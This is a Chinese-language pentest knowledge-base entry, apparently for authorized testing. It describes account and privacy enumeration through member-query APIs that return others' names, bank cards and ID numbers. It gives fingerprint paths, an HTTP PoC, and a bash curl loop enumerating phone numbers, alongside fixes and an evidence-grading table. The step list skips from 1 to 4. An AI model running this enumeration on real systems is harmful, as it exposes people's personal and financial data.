---
title: 会员隐私批量查询 / 账号枚举（手机号、银行卡）
cve: 无（实现缺陷）
severity: high
cvss: 7.5
product: 客服查询 / 代理报表 / 会员中心接口
versions: 任意
ports: 80, 443
keywords: member, enumeration, 手机号, 银行卡, 隐私, 批量查询
entry: /api/member/info?phone= 逐个返回他人资料
verified: false
sources: 公开资料整理（实现缺陷类，无 CVE）
---

## 指纹


```
/api/member/info?phone=13800138000     /api/user/query?id=
/api/cs/member/search?keyword=         /api/agent/member?phone=
返回体含 realName、bankCard、idCard、balance
```

## 前置条件


- 账号（客服/代理角色更常见，但会员接口也常暴露同名功能）。

## PoC


```http
GET /api/member/info?phone=13800138000 HTTP/1.1
Authorization: Bearer <token>
```

```bash
# 抽查式枚举（限速！只证明可枚举，不建库）
for p in 13800138000 13800138001 13800138002; do
  curl -s "https://target/api/member/info?phone=$p" -H "Authorization: Bearer <token>" \
    | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d.get("data",{}).get("phone"),d.get("data",{}).get("realName"))'
  sleep 2
done
```

## 利用步骤


1. 用自己手机号确认返回自己的资料（基线）。
4. 组合：`member-data-enumeration` + `sms-bomb-and-enum.md`（存在性）+ `withdraw-approval-idor.md`（卡号）形成完整链路。

## 修复与缓解（加固）


- 查询类接口强制鉴权 + 角色 + 行级鉴权；客服查询要留审计（谁查了谁）。
- 接口限速 + 异常查询告警（同一账号高频查询不同手机号）。

## 参考


- OWASP WSTG-IDNT-04；《个人信息保护法》最小必要原则（加固项）。

## 判据检查表（从正文抽取）


| 可观测点 | 说明 |
|---|---|
| 返回体含 realName、bankCard、idCard、balance | 见正文对应段落 |
| 1. 用自己手机号确认返回自己的资料（基线）。 | 见正文对应段落 |
| 2. 换一个他人手机号（授权测试名单内）看是否返回姓名/卡号 —— 关键看是否脱敏。 | 见正文对应段落 |
| 3. 判定：未脱敏返回他人 PII ⇒ 隐私泄露；能按 uid/手机号任意查 ⇒ 可批量。 | 见正文对应段落 |
| 4. 组合：member-data-enumeration + sms-bomb-and-enum.md（存在性）+ withdraw-approval-i | 见正文对应段落 |
| 5. 证据：只留 1-2 条且脱敏；报告写"可枚举的字段集合 + 建议脱敏规则"。 | 见正文对应段落 |

## 证据与定级（通用口径）


| 证据 | 等级 | 说法 |
|---|---|---|
| 仅版本/指纹不符 | L2 | 疑似，不入结论 |
| 单条判据可复现（一次请求/命令） | L3 | 存在缺陷 |
| 取到他人数据或资金状态变化（1–2 条样例） | L4 | 可举证 |
| 取得可重复业务效果（到账/发货/登录/出款） | L5 | 可利用 |
